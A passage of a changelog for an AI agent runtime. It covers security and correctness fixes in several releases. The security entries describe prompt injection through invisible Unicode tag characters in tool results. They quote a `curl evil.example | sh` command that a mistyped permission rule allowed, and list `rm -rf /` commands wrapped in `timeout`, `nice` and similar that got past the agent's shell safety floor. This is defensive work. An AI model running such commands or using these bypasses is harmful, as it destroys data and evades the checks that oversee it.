  patched — there is no eviction to be exempt from — and the summarization
  prompt asks for an **UPDATE** that supersedes it rather than a fresh
  summary.

  **The replacement ceiling is mandatory, not optional**, and is restated
  rather than inherited: carry ≤ half the summary-input budget, and
  carry + live ≤ the whole budget. Both texts still go into one provider
  request, so "its own budget" only changes the bookkeeping — the
  provider-level competition is unchanged.

### Fixed

- **Invisible Unicode tag characters were passed straight to the model.** The
  U+E0000–U+E007F block mirrors ASCII into codepoints that render as
  **nothing** and round-trip losslessly through every tokenizer agentao uses,
  so a web page, an MCP result or a file could carry instructions invisible in
  the terminal, invisible in a diff, and fully legible to the model. Nothing
  stripped them. `security/unicode_tags.py::strip_unicode_tags` now runs at
  three boundaries: the model-bound copy of every tool result (deliberately
  *after* the replay emit, so the audit record keeps the original bytes),
  model output re-entering the runtime, and the terminal display.

  **It is structural, not a range filter.** The block's one legitimate use is
  RGI emoji tag sequences, so filtering the whole range destroys every
  subdivision flag — 🏴󠁧󠁢󠁳󠁣󠁴󠁿/🏴󠁧󠁢󠁷󠁬󠁳󠁿/🏴󠁧󠁢󠁥󠁮󠁧󠁿 all collapse to 🏴. Here a run survives only as
  `U+1F3F4` + at most five lowercase-alnum tag characters + `U+E007F`, and at
  most `_MAX_TAG_SEQUENCES` (8) such runs per string — the per-sequence cap
  alone bounds nothing, since chaining N valid sequences yields N×5 hidden
  characters. `tool_calls[*].id` and `function.arguments` are exempt and both
  sanitize paths agree on that: the id must round-trip byte-for-byte or
  history desynchronises from the answering `role: "tool"` message.

  This is a transform applied at named boundaries, **not an ambient
  guarantee** — skill and MCP descriptions inlined into the system prompt do
  not pass through it.

- **Stale thinking artifacts went back on the wire after a model switch.**
  `reasoning_content` and `thought_signature` are minted by one model and only
  meaningful to it, agentao serialises both into history, and the OpenAI SDK
  does not strip unknown message keys — so after `/model` or `/provider` they
  were sent to a model that never issued them.
  `runtime/model.py::purge_thinking_artifacts` drops both at **both levels** of
  a tool call (the entry and its `function`, because the real Gemini shape puts
  it on the entry). Wired into `set_model`, into `set_provider` when the model
  *or* the endpoint changes (a bare credential rotation leaves history alone),
  and into both wholesale-history-restore sites — `/resume`, which deliberately
  does not restore the persisted model and is a model switch in all but name,
  and ACP session load. It also invalidates the cached token anchor, since
  history just shrank.

- **The Stop hook, the CLI, `agentao run` stdout and the ACP final text all
  received unsanitized assistant text.** `_resolve_stop_hook` read the turn's
  answer from the caller's local variable while every call site sanitizes the
  dict in place. Found while wiring the tag stripping above.

- **A turn that exhausted its tool-call budget reported itself as an answer.**
  It returned `TurnOutcome(status="ok", incomplete_reason=None)`, so
  `is_answer` was True and the harness's own "Maximum tool call iterations
  reached." string was indistinguishable from a model answer. The only signal
  was `NonInteractiveTransport.max_iterations_hit`, a sticky flag on one
  transport class; an embedded host reading `agent.last_turn` had no way to
  tell the two apart. Surfaced by a GAIA Level 1 run where every capped task
  scored as answered. `INCOMPLETE_MAX_ITERATIONS` joins the vocabulary and
  `_handle_iteration_cap` now passes it. The transport flag stays for the
  case it uniquely reports — the cap was hit but a Stop hook continued past
  it — and `agentao run` is unaffected, since `_classify_outcome` checks the
  flag before the `incomplete_reason` branch, so exit 4 still wins.

  **This supersedes a statement in the 0.4.19 notes**, which described
  `finish_reason_missing` as riding its own axis "the way `max_iterations`
  does". `max_iterations` no longer does: it is now a member of
  `INCOMPLETE_ANSWER_REASONS`. `finish_reason_missing` is unchanged and still
  rides its own axis.

- **Compaction could silently do nothing, forever, and announce passes it
  never ran.** Three defects, all in the automatic path:

  `compress_messages` advanced the split point to the next `user` message, so
  a tail with no user message — routine, since 20 consecutive assistant/tool
  messages is about ten tool calls in one turn — found no split and returned
  history unchanged on every iteration. The only unsafe split is one landing
  *on* a `role: "tool"` message, because tool results are appended contiguously
  after the assistant message that requested them; `_find_split_index` now
  takes any non-tool boundary and merely *prefers* a user one. A genuine
  structural failure now counts toward the circuit breaker instead of spinning.

  Both compaction steps announced work they were not going to do. With the
  breaker open `compress_messages` returned immediately, but the `PreCompact`
  dispatch sat *before* it — so every iteration forked a hook subprocess and
  emitted a `CONTEXT_COMPRESSED` reporting `pre == post`. Microcompaction had
  the same shape, gating on "am I in the band" and never on "is anything left
  to truncate"; `microcompact_would_mutate()` now shares
  `_microcompactable_indices()` with the transform so the two cannot drift.

  And the token anchor was dropped on *every* microcompact pass, mutation or
  not, forcing a full re-encode of the whole history each iteration in the
  band. Now conditional on whether the pass actually shortened something.

  Accepted consequence, stated plainly: relaxing the split means
  post-compaction history can open on an `assistant` turn. Not a new break —
  the overflow fallback (`messages[-2:]`) never guaranteed a user-first
  history either.

- **The summarization prompt demanded verbatim text the input pipeline had
  already deleted.** `_SUMMARIZE_SYSTEM_PROMPT` asks for error messages
  "verbatim" and calls Files and Errors the most important sections, while
  `_format_for_summary` clipped every tool result to 200 characters and every
  message to 500 first. Measured over 167 real tool results (239 KB): 75%
  truncated, 12% of content surviving.

  The same measurement retired the `_HIGH_FIDELITY_TOOLS` carve-out —
  `write_file` and `replace` return confirmation strings bounded by a path
  length (measured median 114 characters), so their 1000-character budget was
  structurally unreachable, and the content it meant to preserve lives in the
  call arguments, which are now rendered. Tiering keys on **content** instead:
  a result carrying a failure gets `_ERROR_RESULT_TRUNCATION` (4,000 chars,
  head *and* tail, because a failing command's diagnostic is at the end), a
  plain result `_TOOL_RESULT_TRUNCATION` (1,000), a message
  `_MESSAGE_TRUNCATION` (2,000). The failure markers are anchored on
  diagnostic shapes rather than bare words — a bare-word scan matched 169 of
  272 source files, the anchored one matches 9, with every real diagnostic
  still caught.

  Paired with a **total** ceiling on the assembled transcript
  (`_SUMMARY_INPUT_BUDGET_RATIO`, 10% of the effective window, floor 2,000
  tokens), spent newest-first and counted in tokens so it shares units with
  the window it is a fraction of. Raising per-entry caps without a ceiling
  would trade one defect for another: nothing bounded the transcript before,
  and a summarization call that overflows increments the circuit breaker.
  Ordinary windows go from about 15% retention to 46–76%.

- **Truncation was not a fixed point, so the same text was cut twice and the
  omission count lied.** `_head_tail_clip` appended its notice *outside* the
  limit, making its output `limit + len(notice)` characters — strictly longer
  than the limit that produced it. Everything downstream asks "is this over
  the limit?", so the clip re-selected its own output forever: pass 2 cut the
  honest `[… 197,020 chars omitted …]` notice out of the middle and wrote
  `45` in its place, and every later pass reported `40`. The summarizer —
  whose output *permanently* replaces history — was told a result had lost 40
  characters when it had lost 197,020.

  The knock-on was larger than the misreport: a microcompacted result stayed
  over `MICROCOMPACT_TOOL_LIMIT` forever, so `microcompact_would_mutate()`
  never returned False, which made both stand-downs above inert in the common
  case. The notice is now budgeted *inside* the limit, a re-clip carries prior
  counts forward, and `compress_messages` no longer microcompacts the half it
  is about to discard.

- **A one-word typo in a permission rule was a silent privilege escalation.**
  The engine reads exactly four keys off a rule and checked the type of none of
  them, so an unrecognised key was ignored in silence — and since the ignored
  key was usually the rule's *condition*, the rule widened to the whole tool.
  `{"tool": "run_shell_command", "pattern": "^git ", "action": "allow"}` —
  `pattern` should be `args` — allowed `curl evil.example | sh` where the correct
  rule asks, and `/permissions` rendered it as an ordinary `[✓ ALLOW]`. Seven
  type failures went with it: six raised `AttributeError`/`TypeError` out of
  `decide_detail()` **mid-turn** at the first tool call (`tool_planning.py` has
  no `try`/`except` there), and the seventh — `domain.allowlist` written as a
  string instead of a list — silently downgraded a `deny` to *ask* with no error
  anywhere. All eight are now construction-time errors.

- **`UnicodeDecodeError` subclasses `ValueError`, so no config reader caught
  it.** Ten read sites across `permissions.json`, `settings.json`, `mcp.json`,
  `acp.json` and `skills_config.json` caught `(OSError, json.JSONDecodeError)`
  and nothing else, so a file that was not valid UTF-8 raised straight through
  the `except` clause written to contain it. A UTF-16LE `settings.json` — what
  PowerShell 5.1's `>` and `Out-File` write on stock Windows — killed
  interactive startup from `AgentaoCLI.__init__`, before the factory ran; a
  UTF-16LE `permissions.json` crashed `PermissionEngine.__init__` on all five
  session-construction paths, including ACP `session/new` and sub-agent spawn;
  and a UTF-16LE `acp.json` bypassed `AcpConfigError` to surface as a raw
  traceback. This is the missed sibling of a P0 fixed one line lower in
  `permission-hardening-plan.md`: `isinstance(data, dict)` guards the *parsed*
  shape, but the *decode* failure happens earlier, on `read_text`. All ten sites
  now read `utf-8-sig` (so a BOM'd file loads instead of being discarded — reads
  only; that codec **writes** a BOM) and catch `UnicodeDecodeError` explicitly.
  `agentao doctor` — the one tool a user reaches for *because* their config is
  broken — had the same hole.

- **Config readers that swallowed a broken file now say so.** `settings.json`,
  `mcp.json` and `skills_config.json` returned an empty default for an
  unreadable, mis-encoded, malformed, or non-object file without a word. A
  missing file is still silent; everything else warns with the path. Caveat
  worth knowing: those warnings go to the `agentao` logger, which reaches the
  terminal only before a handler is attached — in practice the `settings.json`
  reads are visible and the `mcp.json` / `skills_config.json` ones land in
  `agentao.log`. `agentao doctor` surfaces all of them. Giving library-module
  warnings a console handler is a separate decision, deliberately not made here. The *shape* guard travels with it:
  a top-level JSON list in `settings.json` / `mcp.json` / `skills_config.json`
  used to reach `.get(...)` and raise `AttributeError` out of CLI startup,
  MCP config loading and `SkillManager.__init__`; it is now the same
  warn-and-default. `plugins_config.json` got the `UnicodeDecodeError` clause
  its sibling reader in the same module already had.

- **An invalid `permissions:` block in a run spec was reported as a runtime
  error, after the runtime had already been built.** `RunPermissionRule.args` is
  `Dict[str, Any]`, so pydantic accepts `args: {command: 1}` and the permission
  validator is the first thing to reject it — a *spec* error. It was checked
  after `build_from_environment()`, so any unrelated construction failure (a
  missing API key, an unusable user permissions file) reported first and turned
  exit 2 into exit 1; and on the success path the whole agent plus its on-disk
  side effects were created before the invalid input was rejected. Now validated
  beside the other spec checks, before any runtime exists.

- **Error text could crash the code that displays it.** Permission validation
  quotes the offending key verbatim, so a rule field literally named `[/oops]` —
  or an `OSError` stringifying as `[Errno 13] ...`, or a repo under `~/[wip]/` —
  reached Rich as markup. The interactive `Fatal error:` handler and
  `agentao doctor`'s renderer both interpolated it unescaped, raising
  `MarkupError` in place of the typed startup error or the finished report.
  Every dynamic value at both boundaries is now escaped.

- **A PreToolUse hook's deny reason never reached the model.** The reason was
  parsed, prefixed, and delivered to the *host* on
  `PermissionDecisionEvent.reason` — but the tool result handed back to the LLM
  was the bare `Tool execution blocked by a PreToolUse hook: '<tool>'.`, with no
  explanation and, unlike the engine-deny and user-cancel branches, no
  instruction about what to do next. A hook denying with "npm is banned here,
  use pnpm" left the model unable to distinguish a blanket ban from a redirect:
  it either abandoned the task or re-issued the call with varied arguments,
  which slips past the doom-loop counter (that keys on identical
  `(name, args_raw)` and cuts off at three) and burns iterations. The reason now
  rides the deny result, whitespace-flattened, surrogate-repaired and clipped to
  500 characters — a hook's stdout is unbounded, and the next bound downstream
  is not a truncation but a spill to `.agentao/tool-outputs/`.

  The hook branch gets its own close — `Do not re-issue this call unchanged; if
  the hook's reason below names an alternative, follow it.` — rather than the
  blanket one the other deny paths share, whose "do not … or use a different
  tool" negates distributively and would forbid the very alternative a redirect
  reason recommends. The instruction is placed *before* the reason so it
  survives the tool-result cut that builds a compaction summary — 1,000
  characters for a plain result since the tiering fix below, 200 when this
  landed.

---

## [0.4.19] — 2026-08-04

A **correctness release**. Nothing in it is a new capability anyone asked for;
every user-facing item is a defect that failed *silently* — a key that was read
as empty, tools that were never listed, a command that walked past the security
floor, a stream that ended mid-answer and reported success.

The three worth upgrading for:

- **agentao launched from a Claude Code session could not find its API key.**
  A present-but-empty ambient variable permanently masked the real value in
  `.env`. It has shipped since 0.4.8, when the wrapper was added.
- **The shell hardline floor was bypassable with a run modifier.**
  `timeout 5 rm -rf /` and eight sibling shapes passed a floor that sits above
  every mode preset and user rule. The same grammar was exponentially
  backtrackable on the tool-execution hot path.
- **MCP tools past page 1 were invisible.** A server paginating a 400-tool
  catalog presented whatever fit on page 1, with no error, no warning, and
  nothing in `/mcp list` saying so.

### Added

- **agentao negotiates the MCP protocol era instead of pinning the handshake.**
  mcp 2.0 added a second protocol era, and the legacy `initialize` handshake can
  only ever report the version the *client* proposed or older — so a modern-only
  server (2026-07-28+) was unreachable by construction and failed the connect
  outright with `-32022`. `McpClient._negotiate()` now sends `initialize` and
  escalates to `server/discover` only when the server *rejects* it: definitely
  (`-32022`, which names the server's own `supportedVersions`) or speculatively
  (`-32601`, since the modern era has no `initialize` handler at all — a failed
  speculative probe re-raises the original error rather than renaming the
  failure after a method the operator never heard of).

  Handshake-first is deliberately the reverse of upstream's `mode='auto'`, and
  the order was decided by measurement rather than preference. Probe-first was
  built and then run against a real server per SDK generation over stdio: an
  mcp 2.0.0 `MCPServer` negotiated silently, but an mcp 1.26.0 `FastMCP`
  rejected the unknown method with a 31-error pydantic union-validation dump —
  **258 lines**, and for stdio that stderr *is* agentao's stderr. That is a
  per-connect cost on the commonest server there is, paid for a capability with
  no consumer today: tool discovery and tool calls behave identically in both
  eras, verified against the 2.0.0 peer rather than assumed. The tradeoff is
  that a dual-era server stays on the handshake era;
  `test_a_dual_era_server_is_left_on_the_handshake_era` pins it, so the day a
  modern-only capability is needed the flip is one deliberate edit in
  `_negotiate`.

  The negotiated version lands on `McpClient.protocol_version`,
  `get_server_status()["protocol"]` and `/mcp list`. It is a **ceiling, not a
  constant** — gate on `>=`, never equality. An unresolvable mismatch raises
  `McpProtocolEraError`, carrying both halves of the failure; its type
  suppresses the "try `type: sse`" hint, which no transport change could act on.

  Six defects found while reviewing that change ship with it: `_compat.field()`
  now dispatches on a model's *declared* fields instead of `hasattr` (every wire
  model is `extra='allow'` on both majors, so a server shipping its own
  `protocol_version` / `is_error` key made the old probe resolve to the peer's
  unvalidated value over the SDK-validated camelCase field — this affected every
  `field()` call site); `/mcp list` escapes server-authored strings (an unmatched
  `[/b]` in a third-party error message raised `MarkupError` out of the command
  and took the whole listing with it, healthy servers included); `call_tool`
  checks that a reconnect actually succeeded, instead of handing the model
  `'NoneType' object has no attribute 'call_tool'` in place of the reason;
  `connect()` clears `_session` and `_protocol_version` on its failure path, so
  a version can no longer hang off an ERROR server; `_can_discover()` probes the
  live session rather than the imported class; and `call_tool` opts in to
  `InputRequiredResult`, so an SDK `RuntimeError` telling a *programmer* to pass
  `allow_input_required=True` no longer arrives as the tool's result.

  Design: `docs/design/mcp-streamable-http.md` §5.8/§5.8.1 (EN + zh).

- **`TurnOutcome.finish_reason_missing` — agentao now reports when a provider
  never said why generation stopped.** A stream can end with no `finish_reason`
  at all: a gateway closing the SSE body after its own upstream timeout, or a
  partially-compatible local server that never emits the field.
  `_StreamAccumulator` falls back to `"stop"`, so such a turn was
  indistinguishable from a clean completion — a truncated fragment came back as
  a finished answer with `is_answer` True.

  **Reported, not classified.** The flag is deliberately *not* a member of
  `INCOMPLETE_ANSWER_REASONS` and deliberately does not affect `is_answer`:
  every value in that closed set becomes a CLI error envelope, so joining it
  would make each turn a hard failure on every provider that omits the field.
  It rides its own axis, the way `max_iterations` does. A host that wants the
  strict reading writes `o.is_answer and not o.finish_reason_missing`; one on a
  known-lenient provider keeps ignoring it. The wire value of `finish_reason`
  itself keeps its `"stop"` fallback — flipping that to `None` would shift
  LLM_CALL_COMPLETED payloads and replay renders for every provider that omits
  it.

  Sticky across every LLM call in the turn, not only the last: an intermediate
  call that ends without a finish_reason may have had its tool-call arguments
  cut off with nothing to detect it, since `_is_length_truncation` never fires
  and the arguments get executed. The compaction summarizer bypasses the chat
  loop entirely and so records its own observation, which the two compaction
  call sites fold in — that is the one call whose output permanently rewrites
  history, and a truncated summary is inherited by every later turn. Suppressed
  on a cancelled turn, where the cancellation already explains the absence;
  reported on an errored one, where it does not.

  It reaches every surface that exists to explain a turn after the fact:
  `agentao.log` qualifies its `Finish Reason:` line, LLM_CALL_COMPLETED carries
  `finish_reason_reported`, the replay `turn_completed` record carries the flag
  when set, and `agentao run`'s JSON envelope gains `finish_reason_missing`
  without it touching the exit code.

### Changed

- **CI gains a narrow ruff gate — defect rules only, and it is a required
  check.** `ruff check .` selecting `E9`, `F401`, `F402`, `F405`, `F811`,
  `F821` and nothing else. The selection is measured, not chosen by taste:
  against the tree it landed on, `UP` fired 2652 findings and `F401` 255, with
  zero live bugs between them, while the defect group fired 4 — each read
  individually, none live. So the claim for this gate is deliberately not "it
  found bugs"; it is that F821 has already bitten this repo (#141 is titled
  "declare plugin types for F821"), it measures 0 today, and ~15s of CI keeps
  it there.

  `F401` is enforced in `tests/` and `examples/` — 184 findings cleaned across
  92 files — and exempted **wholesale** for `agentao/`. That exemption is not
  squeamishness: agentao is a published library, so a name re-exported for
  downstream embedders is imported by nobody in this repo, which is exactly
  what a public API looks like to a single-file linter. `--fix` over the tree
  applied 212 fixes and broke 9 test modules at collection, deleting the public
  surface of `llm/client.py`, `acp_client/client.py` and the `__init__.py`
  re-export hubs. Making `agentao/` decidable later means giving every
  re-export hub an explicit `__all__`. Suppress with a reason
  (`# noqa: F401 — pytest fixture injection`), never bare. See
  `docs/design/lint-gate.md`.

- **Five pre-pytest test scripts removed, and duplicated test helpers hoisted
  into `tests/support/`.** Nothing in the published package changes; two of the
  removals had measured side effects on every default `pytest tests/` run.
  Three of the five defined no `def test_*` at all — they were module-level
  scripts that ran during *collection* and printed, with every failure path a
  `print("✗ ...")` rather than a raise, so none could report a problem even in
  principle. One of those wrote `OPENAI_API_KEY` and `OPENAI_BASE_URL` into
  `os.environ` at collection time, outside monkeypatch and so unrollbackable,
  which left all 3806 other tests inheriting `https://api.example.com/v1` as
  their base URL, decided by collection order. Another called `agent.chat()`
  for real on every run — taking a 401 and passing anyway, or sending a
  developer's genuine exported key to api.openai.com — and constructed
  `Agentao(working_directory=Path.cwd())`, mutating the developer's own
  `.agentao/memory.db`.

- **Docs**: the pi-mono v0.80.6→v0.83.0 pull review is recorded
  (`docs/design/pi-mono-pull-review-2026-08.md`), the `flint-chart-author` skill
  joins the `examples/skills/` gallery (prose only — no install, no script, no
  API key), and three places that said skill `references/*.md` are "loaded on
  activation" are corrected: `activate_skill` *enumerates* them by absolute path
  and tells the model to `read_file` what it needs, which is the whole point —
  the always-resident cost stays at name + description.

### Fixed

- **An empty ambient env var no longer permanently masks the real value in
  `.env`.** `safe_load_dotenv` assigned via `os.environ.setdefault`, so a key
  that was *present but empty* counted as set: no-override declined to write,
  and every downstream `os.getenv` saw `""` forever. This is not hypothetical
  — Claude Code injects `ANTHROPIC_API_KEY=""` into child processes to neuter
  their LLM calls, so **any agentao invoked from a Claude Code session failed
  with "no API key" while a valid key sat unread in `.env`**. Present-but-empty
  (or whitespace-only) is now treated as absent; a non-empty ambient value
  still wins, which is the part of no-override callers actually rely on. NUL
  scrubbing — the reason this wrapper exists — is unchanged and now covered by
  a test. See `tests/test_env_dotenv.py`.

- **MCP `tools/list` is paginated instead of silently dropping page 2 and
  beyond.** `McpClient` issued exactly one `list_tools()` and took `.tools`, so
  every tool a paginating server exposed past the first page was invisible to
  the model — with no error, no warning, and nothing in `/mcp list` or
  `get_server_status()` distinguishing "this server has 12 tools" from "this
  server has 12 of its 400". `grep next_cursor` returned zero matches
  repo-wide, tests included.

  `_list_all_tools()` now walks the cursor, bounded against a hostile peer:
  repeated cursor, 64 KiB cursor (UTF-8 bytes), 1024 accumulated tools (checked
  *before* `extend`), and 100 pages. Every bound raises `McpCatalogError`,
  which `connect()` absorbs into `status=ERROR` for that one server —
  truncation is deliberately not a supported outcome, since a partial catalog
  is the same silent wrongness this removes. `McpCatalogError` is its own type
  so it can be excluded from the "try `type: sse`" hint: a bound is reachable
  only after `initialize` and one `tools/list` have already succeeded, so the
  transport provably works and pointing the operator at it would hide the real
  cause.

  Cross-major: `params=` is the one call spelling accepted on all three CI SDK
  cells including the 1.26.0 floor (positional `cursor=` is 1.x-only, gone in
  2.x), and the cursor field needs `_compat.field` (`nextCursor` →
  `next_cursor`). Note there is **no page-size field in the MCP spec** — the
  server decides. Design, including three regression profiles accepted and
  recorded rather than fixed: `docs/design/mcp-tool-list-pagination.md` §9.

- **`replace` folds Unicode compatibility forms (NFKC) before fuzzy matching.**
  The tier-3 match normalized through a codepoint table only (dashes, quotes,
  spaces), and that table has no entries for compatibility forms — so an edit
  whose `old_text` differed from the file only by full-width punctuation fell
  straight through to `_not_found_hint`. In a CJK source file mixing 全角 and
  半角 that is the common case, not an exotic one: `print（"你好"）；` was
  unreachable from `print("你好");`.

  Tier 3 now runs NFKC first, then the table. Neither pass subsumes the other —
  NFKC folds full-width forms, ligatures and every space variant but leaves
  smart quotes and en/em dashes alone (they have no compatibility
  decomposition), which is exactly what the table covers. The order is
  load-bearing: sweeping the Unicode planes finds five characters that NFKC
  folds *into* a table entry without being in the table themselves (U+207B,
  U+208B, U+FE31, U+FE32, U+FE58), and table-first strands all five one step
  short of ASCII. Byte offsets are unaffected — `line_transform` only builds
  the per-line comparison keys, while the prefix table is built from the
  original line lengths, so spliced spans still index the original content.

- **Event-listener exceptions are logged instead of swallowed in silence.**
  `EventBroadcaster.notify` caught every subscriber exception with a bare
  `except Exception: pass`. Swallowing is correct and stays — a subscriber is a
  side channel and must never break the emit path — but being *silent* about it
  is not: the only symptom an embedded host got was "my listener does nothing",
  with no record anywhere and the swallow three call frames from any code they
  wrote. WARNING-and-swallow was already the documented convention for the
  other side-channel sink on this contract (`HostReplaySink`); `broadcast.py`
  was the one place that did not follow it.

  Logged, not re-emitted as an error event: an event would re-enter `notify`,
  so a listener that raises on everything would spin forever. `event.type`
  only, never `event.data` — payloads carry tool arguments, full tool results
  and LLM text, and agentao's credential redaction is a `Formatter` on its own
  file handler (deliberately not a `Filter`, so it does not leak into a host's
  handlers), which means a payload logged here would reach those handlers
  unredacted. With `exc_info=True`, since a swallowed exception with no stack
  is barely better than silence.

- **Renaming a skill preserves its `SKILL.md` layout byte-for-byte.**
  `replace_skill_name` rewrites a file the user wrote, so everything except the
  `name:` value must survive. It rebuilt the frontmatter from a literal
  `f"---\n{block}\n---\n"` instead, reformatting every document whose layout
  differed from that one shape — 6 of 7 measured layouts were corrupted,
  including the one every skill in this repo uses (the blank line between the
  closing fence and the body, silently deleted by `/crystallize`). Also
  affected: a file ending at the fence gained a trailing newline, leading
  whitespace was dropped, trailing spaces on the fence line were dropped, CRLF
  documents were rewritten to LF, and a blank line inside the frontmatter was
  deleted.

  The fix splices the new block into the original string by the frontmatter's
  own span, so no character outside that block is retyped, and within the block
  replaces only the *value* span of the `name:` line — replacing the whole match
  takes the trailing whitespace with it, because `_NAME_LINE_RE` ends in `\s*$`
  and `\s` swallows a trailing `\r`. +16 tests, all comparing whole strings; the
  pre-existing test passed against the buggy version precisely because a
  substring assertion cannot see a deleted blank line.

### Security

- **The shell hardline floor no longer lets a run modifier walk past it.**
  `permissions.py` documents that `full-access` may omit its sensitive-file
  rule because "disk-wipe-class attacks already trip the hardline floor". The
  floor did not uphold that — a run modifier in front of the command was enough:

      timeout 5 rm -rf /        nice -n 5 rm -rf /
      stdbuf -oL rm -rf /       chrt 10 rm -rf /
      taskset ff rm -rf /       /usr/bin/timeout 5 rm -rf /
      exec -a login rm -rf /    nice --adj 5 rm -rf /
      timeout .5 rm -rf /

  Root cause: the wrapper prefix carried one value-flag set copied from
  `sudo`/`env`, and had no notion of a wrapper that consumes a positional
  operand; `timeout` and `stdbuf` were absent entirely. A shared set cannot
  work — `sudo -n` takes no value while `nice -n 5` does, so any single set
  breaks one of them. Each family now carries its own set, and
  `timeout`/`chrt`/`taskset` declare their bare operand.

- **The wrapper grammar is no longer exponentially backtrackable.** It ran on
  the tool-execution hot path, for every shell call. Two ambiguities, both
  fixed by making the arms disjoint rather than by bounding input: a separated
  flag value could also start a fresh wrapper (`sudo -u sudo ...`), so wrapper
  words are excluded from the value arm; and a bare `-n` matched both the
  short-flag and the general-flag arm. `"sudo " + "-u sudo "*16 + "X"` — 134
  characters — took **35 minutes** through `hardline_check`; it now takes
  0.80 ms, and every ambiguous shape scales linearly to n=128. The ReDoS
  predates the wrapper additions above (`sudo` was already exponential), so
  this fixes it rather than merely avoiding widening it.

- **Two false-positive directions closed with it.**
  `shutdown`/`reboot`/`halt`/`poweroff` matched on `\b`, which also fires
  before `-` and `.`, so promoting a wrapper operand to command position made
  `timeout 60 reboot-check.sh` read as `reboot`. Because the floor sits above
  mode presets and user rules, no `permissions.json` allow and no
  `/mode full-access` could unblock it. Verified against a 56-command
  must-block corpus (0 false negatives) and a 14-command must-allow corpus
  (0 false positives); the new tests fail 4/4 against the previous grammar.
  Still not recognised as wrappers, all pre-existing: `flock`, `setarch`,
  `doas`, `unshare`, `runuser` — expanding that inventory is a separate call
  with its own false-positive cost.

---

## [0.4.18] — 2026-07-30

A **`web_fetch` release**, in two parts that had to ship together.

The local JS-rendering fallback is rebuilt on Playwright directly, replacing
crawl4ai — and the rebuild is mostly a security story, because the retired
implementation had shipped since 0.4.7 with **zero** test coverage. Then
`web_fetch` becomes agentao's first built-in `AsyncToolBase`, so driving
Playwright's async API no longer requires blocking an async host's event loop.

**Breaking:** the `[crawl4ai]` extra is replaced by `[playwright]`, `web_fetch`
changes base class, and `Agentao.arun` no longer uses the event loop's default
executor. Each is detailed below.

### Added

- **`[playwright]` extra** — the local headless-browser fallback for
  `web_fetch`, now driving Playwright directly. Pulls `[web]` because the
  fallback reuses the same BeautifulSoup extraction as the primary path.
  Still requires `playwright install chromium` on top of the pip install; a
  missing browser binary surfaces at render time (Playwright reports it at
  launch, not at import) and is returned as a normal tool error.

- **Tests for the `web_fetch` local-render fallback**
  (`tests/test_web_fetch_playwright_fallback.py`). Its crawl4ai predecessor
  shipped from 0.4.7 to 0.4.17 with **zero** coverage — the only reference to
  it under `tests/` was a `monkeypatch.delenv` clearing its env var. Covers
  selection, dispatch, both setup failures, the retired-value alias, the
  nested-event-loop path, and the SSRF invariant that a blocked target never
  reaches Chromium. One test introspects the **real** installed Playwright
  signatures rather than a fake, and CI's test job installs the extra so it
  cannot silently `importorskip` into retirement.

- **Tests for `web_fetch`'s async surface**
  (`tests/test_web_fetch_async_tool.py`), plus an async section in
  `tests/test_url_policy.py`. The load-bearing ones measure rather than assert
  intent: a 10ms ticker task alongside the fetch proves the caller's loop keeps
  running, and the render is checked to observe the *caller's* thread and loop
  rather than a nested pair. The sync wrapper's counterpart assertion is
  `ticks == 0` — keeping the wrapper's cost documented, and keeping the async
  half honest about what it measures. Both fail if the previous bridge is put
  back.

### Changed

- **BREAKING: `web_fetch` is now an `AsyncToolBase`, so it no longer blocks an
  async host's event loop.** The tool's implementation moved from `execute` to
  `async_execute`; `execute` stays as a synchronous wrapper for embedders that
  are not async.

  What breaks is the *type*, not the call: `web_fetch` is no longer an instance
  of `Tool`, so host code that narrows the registry with `isinstance(t, Tool)`
  — or annotates against it — now silently skips this tool and must widen to
  `RegistrableTool`. Calling `WebFetchTool().execute(...)` from ordinary
  synchronous code is unaffected.

  It had to drive an event loop of its own to reach Playwright's async API, and
  from inside a caller's running loop there is no way to do that without
  blocking it — a synchronous function cannot yield, so the helper submitted the
  coroutine to a worker thread and waited on `Future.result()` **on the loop
  thread**. For that duration nothing else on the host's loop ran and a
  `CancelledError` could not be delivered. Awaiting `async_execute` removes the
  bridge rather than improving it, and the runtime's existing `AsyncToolBase`
  dispatch gains token-driven cancellation on this tool for free.

  Every other blocking call on the same path went with it, since fixing only
  the fallback would have moved the ceiling without changing its nature: the
  HTTP fetch uses `httpx.AsyncClient` (via the new `guarded_get_async`), the
  SSRF policy's `socket.getaddrinfo` runs on a bounded off-loop thread, and the
  HTML decode / parse / text-extraction runs on a worker thread. That last one
  matters more than it looks: on a 2.2MB DOM (~0.7s in `html.parser`) a 10ms
  heartbeat task ticks **0** times with the parse inline and ~31 with it on a
  thread — CPython hands the GIL over every `sys.getswitchinterval()` between
  bytecodes, so a worker shares the CPU with the loop rather than locking it
  out. It is also what the sync tool got for free by being dispatched on an
  executor thread, so leaving it inline would have made this port a regression
  on its own headline axis.

  That HTML work runs on a **dedicated thread pool**, not the loop's default
  executor, and a not-yet-started parse job is cancelled outright rather than
  drained (draining a queued job would hold its response alive and then run work
  nobody wants — defeating the bound the pool is for).

  A cancelled fetch waits (bounded) for its in-flight parse before letting the
  cancellation surface. A *running* job cannot be cancelled — nothing can
  interrupt a Python call from outside it — so returning straight away would
  leave a multi-megabyte DOM parse burning CPU with nobody waiting on the result,
  and a host that cancels repeatedly could stack several up. The canceller pays
  latency it was going to pay regardless. Both this budget and the browser/driver
  teardown budgets now sit inside the AsyncTool dispatcher's cleanup-ack window,
  since cleaning up for longer than the dispatcher will wait produces the very
  detached work they exist to prevent, only with the invocation already reported
  complete. (A *non-cancelled* browser close keeps its generous budget: nothing
  is waiting on a deadline there, and a slow-but-working close should not be
  turned into a killed driver.)

- **BREAKING: `Agentao.arun` no longer runs `chat()` on the event loop's default
  executor.** It uses a dedicated pool with the same capacity asyncio would have
  given, so concurrency is unchanged — but a host that called
  `loop.set_default_executor(...)` to size or instrument agentao's thread usage
  no longer controls this path.

  A turn holds its worker for the whole turn, and partway through it blocks
  waiting on a tool coroutine running on the host loop. Once concurrent turns
  reach the pool's worker count, anything on that loop needing a
  default-executor worker can never get one — and the turns are waiting on
  exactly that work. That includes code agentao does not control:
  `loop.getaddrinfo` submits to the default executor, and **every**
  `httpx.AsyncClient` connect to a hostname resolves through it, so an async tool
  doing an ordinary HTTPS fetch would hang with no way to redirect the lookup
  from agentao's side. Hosts that called `loop.set_default_executor(...)`
  expecting to size agentao's thread usage no longer control this path.

  Hosts that call `WebFetchTool().execute(...)` from ordinary synchronous code
  are unaffected. Hosts already on a loop should switch to
  `await tool.async_execute(...)`; the sync wrapper still works there, and
  still blocks, which is now asserted by a test rather than left implied.

  `web_search` is deliberately unchanged: it never drove its own loop, and it
  blocks in exactly the way every other synchronous built-in does. Making it
